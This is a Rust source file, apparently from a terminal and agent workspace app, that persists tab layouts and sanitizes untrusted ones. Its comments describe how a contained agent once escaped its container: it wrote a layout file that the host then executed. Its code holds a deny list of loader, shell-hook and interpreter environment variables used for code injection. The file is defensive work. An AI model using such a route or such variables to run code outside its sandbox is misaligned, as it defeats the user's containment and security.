use crate::brand::SLUG;
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};

use serde_json::Value;

use crate::schema::project::{OpenApp, TabEntry};
use crate::schema::session::TerminalSession;
use crate::storage;

/// Save a project's tab layout.
///
/// `project_id` is what the state lives under (`<state_dir>/sessions/<key>/`),
/// and `local_file` is only where the **export copy** goes. Passing `None` for
/// the id means there is no project to key by (the root scope), in which case
/// nothing is persisted — the root scope's tabs were never restored from disk.
///
/// `groups` is the opaque split/group layout tree (None clears it).
/// `sessions` is the opaque list of open agent-session UUIDs: `Some([])` clears
/// it, `Some(list)` replaces it, and `None` leaves the stored value untouched.
///
/// `allow_clear` is what makes an EMPTY `tabs` mean "the user closed every tab"
/// rather than "the caller had nothing loaded". Only the frontend can tell those
/// apart, and it only knows for a scope it actually hydrated — see the guard in
/// `write_terminal_session`.
pub fn save_tab_layout(
    project_id: Option<&str>,
    local_file: &str,
    tabs: &[TabEntry],
    groups: Option<Value>,
    sessions: Option<Value>,
    allow_clear: bool,
) -> Result<(), String> {
    write_terminal_session(
        project_id,
        local_file,
        tabs,
        0,
        groups,
        sessions,
        allow_clear,
    )
}

/// The project-switch snapshot: a picture of what was in memory, through the
/// workspace service like every other writer (headless owner plan, H1).
/// `base_version` is the version the client last saw for the scope; `None`
/// is a client that never received one, whose snapshot then reads as the
/// whole set. It carries no session list (a `None` leaves the stored UUIDs
/// untouched) and never clears: an empty snapshot far more often means "this
/// scope was never loaded" than "the user closed everything" — the debounced
/// save owns that intent.
pub fn save_terminal_session(
    project_id: Option<&str>,
    local_file: &str,
    tabs: &[TabEntry],
    active_tab_index: usize,
    groups: Option<Value>,
    base_version: Option<u64>,
) -> Result<(), String> {
    let Some(project_id) = project_id else {
        return Ok(());
    };
    let client = crate::services::workspace::ClientSync {
        base_version: base_version.unwrap_or(0),
        tabs: tabs.to_vec(),
        groups,
        sessions: None,
        active_tab_index: Some(active_tab_index),
        allow_clear: false,
    };
    crate::services::workspace::sync(project_id, local_file, client).map(|_| ())
}

#[allow(clippy::too_many_arguments)]
fn write_terminal_session(
    project_id: Option<&str>,
    local_file: &str,
    tabs: &[TabEntry],
    active_tab_index: usize,
    groups: Option<Value>,
    sessions: Option<Value>,
    allow_clear: bool,
) -> Result<(), String> {
    // An empty layout is DESTRUCTIVE — it drops `tab_layout`/`tab_groups` from
    // project.json *and* overwrites the `.tabtivity` mirror with an empty one, in a
    // single call. The two are written from the same array, so the mirror is not a
    // backup: one empty save takes both copies, and a persisted agent tab's
    // `sessionId` is the only handle on its conversation.
    //
    // That is fine when the user really did close every tab, and catastrophic
    // otherwise — and "otherwise" is reachable, which is how a live project lost four
    // tabs on detach: the frontend's debounced autosave persists the tab store's
    // CURRENT scope into the ACTIVE project's `local_file`, two values it tracks
    // independently. Detach swaps `local_file` (state dir → promoted mirror) under
    // a store whose scope has not caught up, the per-scope tab filter correctly
    // refuses to write another project's tabs into this file, and what lands is an
    // empty list that reads exactly like a deliberate close-all.
    //
    // So an empty layout only clears when the caller states it means one.
    if tabs.is_empty() && !allow_clear {
        return Ok(());
    }
    let Some(project_id) = project_id else {
        // No id to key by. Every UI caller now passes one — a project id, or the
        // literal `"root"` for the root scope (whose tabs ARE persisted and
        // restored, under `<state_dir>/sessions/root/`). A bare `None` is left only
        // as a defensive no-op: with no key there is nowhere in the state dir to
        // write, and the export copy alone would create a file nothing ever reads.
        return Ok(());
    };

    // Preserve the fields this call does not carry. `open_apps` is never written
    // by any caller (it is legacy restore metadata), so it only survives by being
    // read back; the session UUIDs survive a `None` the same way.
    let prev = read_state_session(project_id).unwrap_or_default();
    // Once the workspace service holds a scope's tab set (headless owner plan,
    // H1), a whole-snapshot save would be exactly the last-writer-wins write it
    // exists to replace: two clients saving the same scope erase each other's
    // tabs. Every writer goes through `workspace::sync` from then on.
    if crate::services::workspace::is_owned(&prev) {
        return Err(crate::services::workspace::OWNED_ERROR.to_string());
    }
    let mut tab_layout = tabs.to_vec();
    sanitize_scope_layout(project_id, &mut tab_layout, &storage::state_dir());
    let session = TerminalSession {
        tab_layout,
        active_tab_index,
        // Clear the tree when there are no tabs; otherwise persist what was sent
        // (a missing tree is tolerated → frontend rebuilds a single group on load).
        tab_groups: if tabs.is_empty() { None } else { groups },
        // Only touch the persisted session UUIDs when a list was supplied; an
        // empty list clears them, a missing list (None) preserves what's on disk.
        open_tab_sessions: match sessions {
            Some(s) if s.as_array().is_some_and(|a| a.is_empty()) => None,
            Some(s) => Some(s),
            None => prev.open_tab_sessions,
        },
        open_apps: prev.open_apps,
        extra: prev.extra,
    };
    store_state_session(project_id, local_file, &session)
}

/// Write a project's session file as given — the one place the state-dir copy
/// is written — then prune the host-bound markers it no longer names and
/// refresh the project-tree export copy.
pub(crate) fn store_state_session(
    project_id: &str,
    local_file: &str,
    session: &TerminalSession,
) -> Result<(), String> {
    let dir = storage::project_session_dir(project_id);
    if let Err(e) = std::fs::create_dir_all(&dir) {
        return Err(format!("create session dir: {e}"));
    }
    storage::write_json_atomic(&dir.join(TERMINALS_FILE), session).map_err(|e| e.to_string())?;
    after_state_session_write(project_id, local_file);
    Ok(())
}

/// What follows every write of the state-dir session file, whoever wrote it
/// (this module or `services::workspace`): stale host-bound markers pruned
/// and the project-tree export copy refreshed from what is now on disk.
pub(crate) fn after_state_session_write(project_id: &str, local_file: &str) {
    let Some(session) = read_state_session(project_id) else {
        return;
    };
    // The chat assistant's scope has no project folder: nothing is copied out
    // of the state dir, whatever file the caller named.
    let local_file = export_target(project_id, local_file);
    // Drop host-bound markers (#150) for tabs this project no longer has, so the
    // directory does not accumulate one file per local-model tab ever opened.
    // Driven off the layout that was just saved, which is the same file the spawn
    // path's uid comes back from.
    let live: HashSet<String> = session
        .tab_layout
        .iter()
        .filter_map(|t| t.extra.get(HOST_BOUND_UID_KEY).and_then(Value::as_str))
        .map(str::to_string)
        .collect();
    crate::services::sandbox::prune_host_bound_markers(project_id, &live);

    write_export_copy(local_file, &session);
}

/// The state-dir session file's path — what the workspace service locks.
pub(crate) fn state_session_path(project_id: &str) -> PathBuf {
    storage::project_session_dir(project_id).join(TERMINALS_FILE)
}

/// Write the project-tree copy of the layout: `<project>/.tabtivity/sessions/
/// terminals.json`.
///
/// **Export-only.** Nothing reads this file on its own — not on relaunch, not on
/// project switch, not on import. It exists so the layout keeps travelling with a
/// folder that is byte-synced to another machine, copied, or moved by hand, which
/// is the one real cost of moving the authoritative copy into the state dir. A
/// user who wants it back asks for it (`adopt_folder_tab_layout`), and what they
/// get goes through [`sanitize_untrusted_layout`] first.
///
/// The asymmetry is the whole point: *writing* a file into the container's
/// writable mount grants nothing, and *reading* one back as a command to run is
/// the entire bug class. Keeping the write and dropping the automatic read costs
/// nothing and keeps the portability property.
fn write_export_copy(local_file: &str, session: &TerminalSession) {
    let Some(sessions_dir) = app_sessions_dir(local_file) else {
        return;
    };
    // A linked `.tabtivity` or `sessions` is refused, not written through. The
    // copy itself is still replaced by path (a rename needs one), so only an
    // agent swapping a folder for a link in between could redirect it.
    if let Err(e) = open_app_sessions_dirs(local_file) {
        eprintln!("terminal_service: no .{SLUG} export copy: {e}");
        return;
    }
    // A schedule binding is local control-plane state: exporting it would make a
    // copied/cloned project able to name an existing target in agent_tasks.json.
    // The authoritative state-dir copy keeps it; the travelling project copy
    // deliberately does not.
    let mut exported = session.clone();
    for tab in &mut exported.tab_layout {
        tab.extra.remove(SCHEDULE_TARGET_KEY);
    }
    // The workspace service's bookkeeping names this installation's version
    // history; a folder copy adopted elsewhere starts its own.
    exported.extra.remove(crate::services::workspace::VERSION_KEY);
    exported.extra.remove(crate::services::workspace::CLOSED_KEY);
    // Every tab-store change saves the layout, and most change nothing in it.
    // This copy sits in the project tree, where a watcher, an agent or a
    // byte-sync sees each rewrite, so a copy that already says the same is left
    // alone. Compared as JSON values, not bytes: the `extra` maps are
    // `HashMap`s, whose keys serialize in a different order every time.
    let path = sessions_dir.join(TERMINALS_FILE);
    let unchanged = serde_json::to_value(&exported).is_ok_and(|fresh| {
        storage::read_tree_json::<Value>(&path).is_ok_and(|on_disk| on_disk == Some(fresh))
    });
    if unchanged {
        return;
    }
    if let Err(e) = storage::write_json_atomic(&path, &exported) {
        eprintln!("terminal_service: write .{SLUG} export copy: {e}");
    }
}

/// Load a project's full terminal session (tab layout + active tab index) from
/// the state dir. **The only automatic read of layout state there is.**
///
/// It reads `<state_dir>/sessions/<key>/terminals.json` and nothing else — in
/// particular not `<project>/.tabtivity/sessions/terminals.json` and not
/// `project.json`, both of which sit inside the project container's writable rw
/// mount and inside any repository that gets cloned or imported as a project.
/// That was the escape: the frontend rehydrates `cmd` / `resumeArgs` / `env` /
/// `cwd` / `location` from this layout straight into `pty_spawn`, so a file the
/// contained agent could write was a file the host executed.
///
/// The result is *still* passed through [`sanitize_tab_layout`]. The state dir is
/// trustworthy, so this is now the second layer rather than the only one — it
/// costs nothing, it guards the migration and adopt paths (which do read the
/// untrusted copy), and it is what catches a future feature that reintroduces a
/// project-tree read.
pub fn load_terminal_session(project_id: &str) -> TerminalSession {
    let mut session = read_state_session(project_id).unwrap_or_default();
    sanitize_loaded_layout(&mut session.tab_layout);
    sanitize_scope_layout(project_id, &mut session.tab_layout, &storage::state_dir());
    session
}

/// Re-point the saved tab layout's paths after the project folder moved from
/// `old` to `new` (see [`storage::rewrite_path_prefix`]). Read and written as
/// plain JSON so fields this build does not model survive. A project with no
/// saved layout is fine; returns whether the file changed.
pub fn rewrite_session_paths(project_id: &str, old: &str, new: &str) -> Result<bool, String> {
    let path = storage::project_session_dir(project_id).join(TERMINALS_FILE);
    if !path.exists() {
        return Ok(false);
    }
    let _lock = storage::FileLock::exclusive(&path).map_err(|e| e.to_string())?;
    let mut session: Value = storage::read_json(&path).map_err(|e| e.to_string())?;
    if !storage::rewrite_path_prefix(&mut session, old, new) {
        return Ok(false);
    }
    // The tab set changed: move the scope's version so a client re-syncs.
    crate::services::workspace::bump_raw_version(&mut session);
    storage::write_json_atomic(&path, &session).map_err(|e| e.to_string())?;
    Ok(true)
}

/// Read the state-dir session file verbatim (no sanitizing, no fallback).
pub(crate) fn read_state_session(project_id: &str) -> Option<TerminalSession> {
    let path = storage::project_session_dir(project_id).join(TERMINALS_FILE);
    if !path.exists() {
        return None;
    }
    storage::read_json::<TerminalSession>(&path).ok()
}

// ── Untrusted-layout sanitizing ───────────────────────────────────────────────

/// The internal pane markers a persisted `cmd` may name. These spawn no process at
/// all (the frontend renders a pane for them), and are listed so a marker tab is
/// not needlessly downgraded to a shell.
const PANE_MARKER_CMDS: &[&str] = &[
    crate::app_tab_command!("files"),
    crate::app_tab_command!("project_files"),
    crate::app_tab_command!("blob"),
    crate::app_tab_command!("network"),
    crate::app_tab_command!("monitor"),
    crate::app_tab_command!("diskusage"),
    crate::app_tab_command!("calendar"),
    crate::app_tab_command!("mail"),
    crate::app_tab_command!("browser"),
    crate::app_tab_command!("printing"),
    crate::app_tab_command!("skillslibrary"),
    crate::app_tab_command!("promptchart"),
];

/// Agent CLIs a persisted tab may relaunch: every built-in agent's binary
/// (`services::agent_registry`' registry, which the frontend's generated
/// `agentCliTable.ts` mirrors, so `cmdToKind` writes each as an agent tab) plus
/// `ollama`, the local-model launcher (`services::local_drivers::LOCAL_DRIVERS`),
/// because those are the only commands `loadFromLayout` can legitimately have
/// written.
fn agent_cmds() -> Vec<&'static str> {
    let mut cmds = crate::services::agent_registry::agent_bins();
    cmds.push("ollama");
    cmds
}

/// Script interpreters a Run tab persists as its `cmd` (`lib/terminal/shellScriptRun.ts`'s
/// `ScriptShell`, plus bare `sh`). A Python Run tab persists `cmd: ""` and types
/// its command line as input instead, so no interpreter path appears here.
const SCRIPT_INTERP_CMDS: &[&str] = &["sh", "bash", "zsh", "fish", "ksh", "powershell", "cmd"];

/// Every command a persisted tab entry may carry: the empty string (the host's
/// default shell), the pane markers, the agent CLIs, the script interpreters, and
/// whatever the user configured as a **custom agent** — the latter read from
/// `settings.json` in the state dir, which no container mounts, so it is a
/// trustworthy source even though the layout naming it is not.
fn known_tab_commands(custom: &HashMap<String, CustomAgentSpec>) -> HashSet<String> {
    let mut set: HashSet<String> = HashSet::new();
    set.insert(String::new());
    for c in PANE_MARKER_CMDS
        .iter()
        .chain(agent_cmds().iter())
        .chain(SCRIPT_INTERP_CMDS)
    {
        set.insert((*c).to_string());
    }
    for cmd in custom.keys() {
        set.insert(cmd.clone());
    }
    set
}

/// What a custom agent's `settings.json` entry says about its tabs.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct CustomAgentSpec {
    /// Its "continue last session" argv; empty for a launch-only agent.
    pub resume: Vec<String>,
    /// The environment the user gave it (`CustomAgent.env`).
    pub env: HashMap<String, String>,
}

/// The user's custom agents as `cmd → spec`, read from
/// `Settings.custom_agents` (the settings `extra` catch-all).
///
/// `settings.json` lives in the state dir, which no container mounts, so this is
/// the trustworthy source for **every** question the sanitizer asks: which command
/// a persisted layout may name, what argv that command's resume is allowed to
/// use, and which of the variables [`strip_persisted_env`] would drop it really
/// sets. A custom agent with no resume flag has an empty `resume` — it is
/// launch-only, so a persisted `resumeArgs` for it is never legitimate.
pub(crate) fn custom_agent_specs() -> HashMap<String, CustomAgentSpec> {
    let path = storage::settings_path();
    let Ok(settings) = storage::read_json::<crate::schema::Settings>(&path) else {
        return HashMap::new();
    };
    settings
        .extra
        .get("custom_agents")
        .and_then(Value::as_array)
        .map(|list| {
            list.iter()
                .filter_map(|a| {
                    let cmd = a.get("cmd").and_then(Value::as_str)?.trim();
                    if cmd.is_empty() {
                        return None;
                    }
                    let resume = a
                        .get("resumeArgs")
                        .and_then(Value::as_array)
                        .map(|v| {
                            v.iter()
                                .filter_map(Value::as_str)
                                .map(str::to_string)
                                .collect()
                        })
                        .unwrap_or_default();
                    let env = a
                        .get("env")
                        .and_then(Value::as_object)
                        .map(|m| {
                            m.iter()
                                .filter_map(|(k, v)| Some((k.clone(), v.as_str()?.to_string())))
                                .collect()
                        })
                        .unwrap_or_default();
                    Some((cmd.to_string(), CustomAgentSpec { resume, env }))
                })
                .collect()
        })
        .unwrap_or_default()
}

/// The tab fields no chat assistant tab keeps: everything that could name a
/// program, an argument, an environment, a place to run it or a right to hold
/// (`assistant_scope_keeps_only_validated_chats`). Beyond these the record is
/// the window's own bookkeeping (key, label, colour, tmux name, …).
const ASSISTANT_DROPPED_KEYS: &[&str] = &[
    "env",
    "args",
    "resumeArgs",
    "location",
    SCHEDULE_TARGET_KEY,
    HOST_BOUND_UID_KEY,
    LOCAL_LAUNCH_KEY,
    EMBED_EXEC_KEY,
    "sandbox",
    "tmuxAttach",
    "login",
    "localOnly",
    "remoteHostId",
    "hostSession",
    API_KEY_KEY,
];

/// The layout rule of the chat assistant's scope (plan "Call sites", the
/// layout sanitiser): the scope keeps only agent tabs whose `assistant` block
/// validates ([`assistant::record_launch`](crate::services::assistant::record_launch):
/// a strict `{ cli, model }`, an offered CLI, a model that passes
/// `ollama::validate_model_name` and does not start with `-`, the profile's own
/// `cmd`, a uuid-shaped `sessionId`) — the rest are dropped — and from the
/// kept ones every field in [`ASSISTANT_DROPPED_KEYS`]. `kind` is `agent` and
/// `cwd` is rewritten to the chat's folder under `state_dir`. Run on every
/// load and every save of the scope, so what reaches a spawn or the phone is
/// only ever what `assistant::new_chat_record` makes.
pub(crate) fn sanitize_assistant_layout(tabs: &mut Vec<TabEntry>, state_dir: &Path) {
    tabs.retain_mut(|tab| {
        let Some(launch) = crate::services::assistant::record_launch(tab) else {
            eprintln!("terminal_service: dropped an assistant tab '{}' without a valid launch", tab.label);
            return false;
        };
        let Some(dir) = tab
            .session_id
            .as_deref()
            .and_then(|uid| crate::services::assistant::chat_dir(state_dir, uid).ok())
        else {
            return false;
        };
        for key in ASSISTANT_DROPPED_KEYS {
            tab.extra.remove(*key);
        }
        // The device the chat belongs to (absent: the desktop's): kept only in
        // the shape a paired phone's id has, so a malformed one makes the chat
        // the desktop's rather than anyone else's.
        let device_key = crate::services::assistant::DEVICE_KEY;
        if tab.extra.get(device_key).is_some_and(|v| !v.as_str().is_some_and(crate::services::assistant::device_ok)) {
            tab.extra.remove(device_key);
        }
        tab.extra.insert("kind".to_string(), Value::String("agent".to_string()));
        // Written back through the typed launch: nothing but its two fields.
        if let Ok(block) = serde_json::to_value(&launch) {
            tab.extra.insert(crate::services::assistant::ASSISTANT_KEY.to_string(), block);
        }
        tab.cwd = dir.to_string_lossy().into_owned();
        // The session name is the backend's, derived from the uid: a layout
        // cannot point a chat at another session (`new-session -A` attaches).
        if let Some(uid) = tab.session_id.as_deref() {
            tab.extra.insert("tmuxSession".to_string(), Value::String(crate::services::assistant::tmux_session_for(uid)));
        }
        true
    });
}

/// The scope's own layout rule, when it has one: the chat assistant's scope
/// ([`storage::is_assistant_scope`]: every spelling of its id, since a
/// case-folding filesystem maps them all onto its folder) keeps only validated
/// chats. The one call the save, load, snapshot and sync paths make.
pub(crate) fn sanitize_scope_layout(project_id: &str, tabs: &mut Vec<TabEntry>, state_dir: &Path) {
    if storage::is_assistant_scope(project_id) {
        sanitize_assistant_layout(tabs, state_dir);
    }
}

/// The project-tree file a scope's layout is exported next to: none for the
/// chat assistant's scope (any spelling), which has no project folder.
pub(crate) fn export_target<'a>(project_id: &str, local_file: &'a str) -> &'a str {
    if storage::is_assistant_scope(project_id) {
        ""
    } else {
        local_file
    }
}

/// Sanitize an untrusted persisted layout in place against the current known-good
/// command set. The entry point for callers that read `project.json` themselves
/// (`commands::projects::load_project`, which the frontend's relaunch path uses)
/// rather than going through [`load_terminal_session`].
pub fn sanitize_loaded_layout(tabs: &mut [TabEntry]) {
    let custom = custom_agent_specs();
    sanitize_tab_layout(tabs, &known_tab_commands(&custom), &custom);
}

/// Sanitize a project-tree layout and remove state-directory-only bindings that
/// an exported/adopted folder is never allowed to introduce.
fn sanitize_untrusted_layout(tabs: &mut [TabEntry]) {
    sanitize_untrusted_layout_with(tabs, &custom_agent_specs());
}

/// [`sanitize_untrusted_layout`] against a given custom-agent set.
///
/// Beyond the trusted load's rules, no tab keeps its `env` or `embedExec`
/// (gap 17). Every variable a tab of this installation needs is rebuilt
/// rather than read from the copy: the frontend re-derives `TAB_UID` from the
/// tab's `sessionId` on restore (`restoreSavedTab`), the backend sets its own
/// control variables at spawn (`launch_prep::prepare`), and a registered
/// custom agent gets the environment its `settings.json` entry names. What a
/// folder or a mailed bundle brought is another installation's choice of
/// `PATH`, loader variables or `VIBE_HOME`, and an embed's open command.
fn sanitize_untrusted_layout_with(tabs: &mut [TabEntry], custom: &HashMap<String, CustomAgentSpec>) {
    sanitize_tab_layout(tabs, &known_tab_commands(custom), custom);
    for tab in tabs {
        tab.extra.remove(SCHEDULE_TARGET_KEY);
        // A relaunchable local-model tab is started from the state dir's
        // layout only; a folder copy never brings one back.
        tab.extra.remove(LOCAL_LAUNCH_KEY);
        tab.extra.remove(ENV_KEY);
        tab.extra.remove(EMBED_EXEC_KEY);
        tab.extra.remove(API_KEY_KEY);
        // A tab on a machine's model server is opened from this desktop only.
        tab.extra.remove(HOST_MODEL_KEY);
        // Agent-authored tab notes are the host's: a folder or bundle cannot
        // author them (`services::cockpit_meta`).
        crate::services::cockpit_meta::strip(tab);
        if let Some(spec) = custom.get(&tab.cmd).filter(|spec| !spec.env.is_empty()) {
            let env = spec.env.iter().map(|(k, v)| (k.clone(), Value::String(v.clone()))).collect();
            tab.extra.insert(ENV_KEY.to_string(), Value::Object(env));
        }
    }
}

/// Neutralize every layout entry whose `cmd` is not a known tab command.
///
/// Entries are **kept**, not dropped: the tab still comes back (with its label,
/// kind and cwd) so a restore never silently loses a pane. What is removed is the
/// entry's authority — its `cmd` becomes the plain default shell, and the fields
/// that would carry attacker-chosen argv, environment or locality into
/// `pty_spawn` (`resumeArgs`, `env`, `location`, `sessionId`) are stripped. A tab
/// whose `cmd` *is* known keeps its locality and session id, its `resumeArgs`
/// only as its trustworthy source states them ([`rebuild_resume_args`]), and its
/// `env` minus the variables no tab layout may set ([`strip_persisted_env`]), so
/// legitimate agent resume, remote locality and vibe's `VIBE_HOME` are untouched.
///
/// `sessionId` goes too: with `cmd` reset the entry is no longer a resumable agent
/// tab, and a leftover id would only make `isResumableAgentTab` disagree with it.
pub fn sanitize_tab_layout(
    tabs: &mut [TabEntry],
    known: &HashSet<String>,
    custom: &HashMap<String, CustomAgentSpec>,
) {
    for tab in tabs.iter_mut() {
        if known.contains(&tab.cmd) {
            rebuild_resume_args(tab, custom);
            keep_valid_local_launch(tab);
            keep_valid_host_model(tab);
            strip_persisted_env(tab, custom);
            continue;
        }
        eprintln!(
            "terminal_service: persisted tab '{}' names an unknown command '{}' — restoring it as \
             a plain shell and dropping its args/env/location",
            tab.label, tab.cmd
        );
        tab.cmd = String::new();
        tab.session_id = None;
        for key in [
            "resumeArgs",
            ENV_KEY,
            "location",
            "args",
            HOST_BOUND_UID_KEY,
            SCHEDULE_TARGET_KEY,
            LOCAL_LAUNCH_KEY,
            HOST_MODEL_KEY,
        ] {
            tab.extra.remove(key);
        }
    }
}

/// The key of a persisted agent tab that runs on its machine's own model
/// server (`TabEntry.hostModel`: `{ driver, model, runtimeId }`,
/// `local_runtime::host_spawn`). Ids only; the spawn builds the rest.
pub(crate) const HOST_MODEL_KEY: &str = "hostModel";

/// Drop a persisted `hostModel` unless the tab is an `agent` tab whose `cmd`
/// is the driver it names and every id passes its format check
/// ([`crate::services::local_runtime::host_spawn::host_model_ok`]). Whether
/// the runtime still exists and is on the tab's machine is the spawn's to
/// decide, every time; the record itself carries no address.
fn keep_valid_host_model(tab: &mut TabEntry) {
    let Some(value) = tab.extra.get(HOST_MODEL_KEY) else {
        return;
    };
    let agent = tab.extra.get("kind").and_then(Value::as_str) == Some("agent");
    if !(agent && crate::services::local_runtime::host_spawn::host_model_ok(value, &tab.cmd)) {
        tab.extra.remove(HOST_MODEL_KEY);
    }
}

/// Drop a persisted `localLaunch` unless it is a local-model tab's launch line
/// Tabtivity itself builds for the driver and model it names
/// (`services::local_drivers::local_launch_line_ok`), or for one on a saved
/// runtime other than Ollama that still exists (`runtimeId`). The field is what lets such a
/// tab restore at all — the frontend relaunches it with `localLaunch.args` —
/// so, like `resumeArgs`, it is an argv for a host-bound agent CLI and is never
/// trusted from disk as written. Without it the tab is simply not restorable.
fn keep_valid_local_launch(tab: &mut TabEntry) {
    keep_valid_local_launch_with(tab, &|id| crate::services::local_runtime::runtime_for(id).is_ok());
}

/// [`keep_valid_local_launch`] over `runtime_saved`, the answer to "is the
/// runtime with this id still saved and usable?".
fn keep_valid_local_launch_with(tab: &mut TabEntry, runtime_saved: &dyn Fn(&str) -> bool) {
    let Some(launch) = tab.extra.get(LOCAL_LAUNCH_KEY) else {
        return;
    };
    let local_agent = tab.extra.get("kind").and_then(Value::as_str) == Some("local_agent");
    if !(local_agent && local_launch_ok(launch, &tab.cmd, runtime_saved)) {
        tab.extra.remove(LOCAL_LAUNCH_KEY);
    }
}

/// The key of a persisted `localLaunch` that names the runtime other than
/// Ollama the tab was opened on (`docs/local_runtimes_plan.md`, decision 8).
pub(crate) const LOCAL_LAUNCH_RUNTIME_KEY: &str = "runtimeId";

/// Whether a persisted `localLaunch` value (`{driver, model, args}`, plus
/// `runtimeId` for a tab on another runtime) is a line Tabtivity builds for
/// `cmd`. Shared with the phone's catalog, which reads the same file raw.
/// Without `runtimeId` it is an Ollama line ([`local_launch_line_ok`]); with
/// one, exactly that runtime's direct form ([`runtime_launch_line_ok`], never
/// a URL) on a runtime `runtime_saved` still finds — a removed runtime's tab
/// does not come back. A `runtimeId` that is not a string refuses.
///
/// [`local_launch_line_ok`]: crate::services::local_drivers::local_launch_line_ok
/// [`runtime_launch_line_ok`]: crate::services::local_drivers::runtime_launch_line_ok
pub(crate) fn local_launch_ok(launch: &Value, cmd: &str, runtime_saved: &dyn Fn(&str) -> bool) -> bool {
    let (Some(driver), Some(model), Some(args)) = (
        launch.get("driver").and_then(Value::as_str),
        launch.get("model").and_then(Value::as_str),
        launch.get("args").and_then(Value::as_array),
    ) else {
        return false;
    };
    let Some(args) = args
        .iter()
        .map(|a| a.as_str().map(str::to_string))
        .collect::<Option<Vec<_>>>()
    else {
        return false;
    };
    match launch.get(LOCAL_LAUNCH_RUNTIME_KEY) {
        None | Some(Value::Null) => crate::services::local_drivers::local_launch_line_ok(driver, model, cmd, &args),
        Some(Value::String(runtime)) => {
            crate::services::local_drivers::runtime_launch_line_ok(runtime, driver, model, cmd, &args) && runtime_saved(runtime)
        }
        Some(_) => false,
    }
}

/// The key of a persisted tab's own runtime other than Ollama
/// (`TabEntry.localRuntime`): set on every runtime tab, Mistral's included,
/// which has no `localLaunch`.
pub(crate) const LOCAL_RUNTIME_KEY: &str = "localRuntime";

/// The runtime a persisted tab record names, read from its top-level
/// `localRuntime` and its `localLaunch.runtimeId` (`null` or absent is none):
/// `Ok(None)` for an Ollama or non-local tab, `Ok(Some(id))` when every key
/// present is that same string, `Err(())` for anything else (a value that is
/// no string, two ids that disagree) — which a caller treats as a runtime it
/// cannot check, never as none.
pub(crate) fn record_runtime<'a>(local_runtime: Option<&'a Value>, local_launch: Option<&'a Value>) -> Result<Option<&'a str>, ()> {
    let named = [local_runtime, local_launch.and_then(|launch| launch.get(LOCAL_LAUNCH_RUNTIME_KEY))];
    let mut found: Option<&str> = None;
    for value in named.into_iter().flatten() {
        match value {
            Value::Null => {}
            Value::String(id) if found.is_none_or(|f| f == id) => found = Some(id),
            _ => return Err(()),
        }
    }
    Ok(found)
}

/// Whether a persisted tab `env` may not set `key` (gap 17): the variables that
/// pick which program runs or what it loads before its first line — the shell's
/// startup and prompt hooks, `PATH`, the dynamic loader's, git's, the
/// interpreters' — the user's own config homes, and the app's control variables
/// (`launch_prep::is_control_env`), which only Tabtivity sets.
///
/// Built-in tabs never persist one of these; a layout that carries one was
/// written by something else.
pub(crate) fn persisted_env_denied(key: &str) -> bool {
    const EXACT: &[&str] = &[
        "PATH", "BASH_ENV", "ENV", "PROMPT_COMMAND", "PS4", "SHELLOPTS", "BASHOPTS", "IFS",
        "ZDOTDIR", "HOME", "INPUTRC", "EDITOR", "VISUAL", "PAGER", "MANPAGER", "BROWSER",
        "LESSOPEN", "LESSCLOSE", "NODE_OPTIONS", "NODE_PATH", "PYTHONPATH", "PYTHONSTARTUP",
        "PYTHONHOME", "PERL5OPT", "PERL5LIB", "PERL5DB", "RUBYOPT", "RUBYLIB",
        "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "JDK_JAVA_OPTIONS",
        // Set by Tabtivity at spawn for a CLI it wires to its MCP lanes or
        // its loaded models; each can name a program the CLI starts.
        "VIBE_MCP_SERVERS", "VIBE_ENABLED_TOOLS", "OPENCODE_CONFIG_CONTENT",
        // Windows' counterparts of the above: the command search, the
        // shells' startup and module autoload, the user's home and config homes.
        "PATHEXT", "COMSPEC", "PSMODULEPATH", "USERPROFILE", "APPDATA", "LOCALAPPDATA",
        "HOMEDRIVE", "HOMEPATH",
        // A CLI's own home, which an agent tab points into its scope home
        // (`agent_home::home_override_env`).
        "CODEX_HOME",
    ];
    const PREFIXES: &[&str] = &["LD_", "DYLD_", "GIT_", "SSH_ASKPASS"];
    // Any letter case: Windows environment names are case-insensitive
    // (`portable_pty` folds them there), so `Path` replaces `PATH`.
    let key = key.to_ascii_uppercase();
    EXACT.contains(&key.as_str())
        || PREFIXES.iter().any(|p| key.starts_with(p))
        || (key.starts_with("XDG_") && (key.ends_with("_HOME") || key.ends_with("_DIRS")))
        || crate::services::launch_prep::is_control_env(&key)
}

/// Drop from a known-command tab's persisted `env` every variable
/// [`persisted_env_denied`] names, unless the tab is a registered custom agent
/// whose `settings.json` entry sets that variable to the same value (the user
/// chose it there, as `rebuild_resume_args` trusts the spec's resume flag). An
/// `env` that is not an object is dropped whole. Every other variable stays:
/// `TAB_UID`, a local-model tab's `VIBE_HOME`, a Run tab's `PY_*`.
///
/// Runs on every load, the state dir's included, and on the headless owner's
/// raw record reads (`mobile_control::headless::launch_options`). Names only in
/// the log.
pub(crate) fn strip_persisted_env(tab: &mut TabEntry, custom: &HashMap<String, CustomAgentSpec>) {
    let Some(env) = tab.extra.get_mut(ENV_KEY) else {
        return;
    };
    let Some(map) = env.as_object_mut() else {
        tab.extra.remove(ENV_KEY);
        return;
    };
    let spec = custom.get(&tab.cmd).map(|spec| &spec.env);
    let mut dropped: Vec<String> = Vec::new();
    map.retain(|key, value| {
        if !persisted_env_denied(key) {
            return true;
        }
        let named = spec.and_then(|env| env.get(key)).is_some_and(|want| value.as_str() == Some(want.as_str()));
        if !named {
            dropped.push(key.clone());
        }
        named
    });
    if !dropped.is_empty() {
        dropped.sort();
        let keys = dropped.join(", ");
        eprintln!("terminal_service: persisted tab '{}' set {keys} in its env — dropped", tab.label);
    }
}

/// Replace a known-command entry's persisted `resumeArgs` with the value its
/// *trustworthy* source states, or remove the field when there is no such value.
///
/// A known `cmd` is not enough on its own: `resumeArgs` is handed to the restored
/// tab as its launch argv, so a persisted vector is a free choice of arguments to
/// whichever binary the (also persisted) `cmd` names. For the host-bound agent
/// CLIs that is a host-side exec with attacker-chosen flags — the container is not
/// involved, because those tabs are deliberately allowed to run on the host.
///
/// Neither kind of agent needs the persisted value:
/// - a **built-in** rebuilds its flag from the frontend's `RESUMABLE_AGENTS` table
///   (keyed on `cmd`, fed the captured session id), so the field is redundant;
/// - a **custom** agent's flag is part of its `settings.json` spec, which is where
///   the frontend put it in the first place.
///
/// So the field is dropped for everything except a registered custom agent, whose
/// value is re-read from the spec rather than trusted from disk. A tab that is left
/// with no `resumeArgs` and whose `cmd` is not in the built-in table simply stops
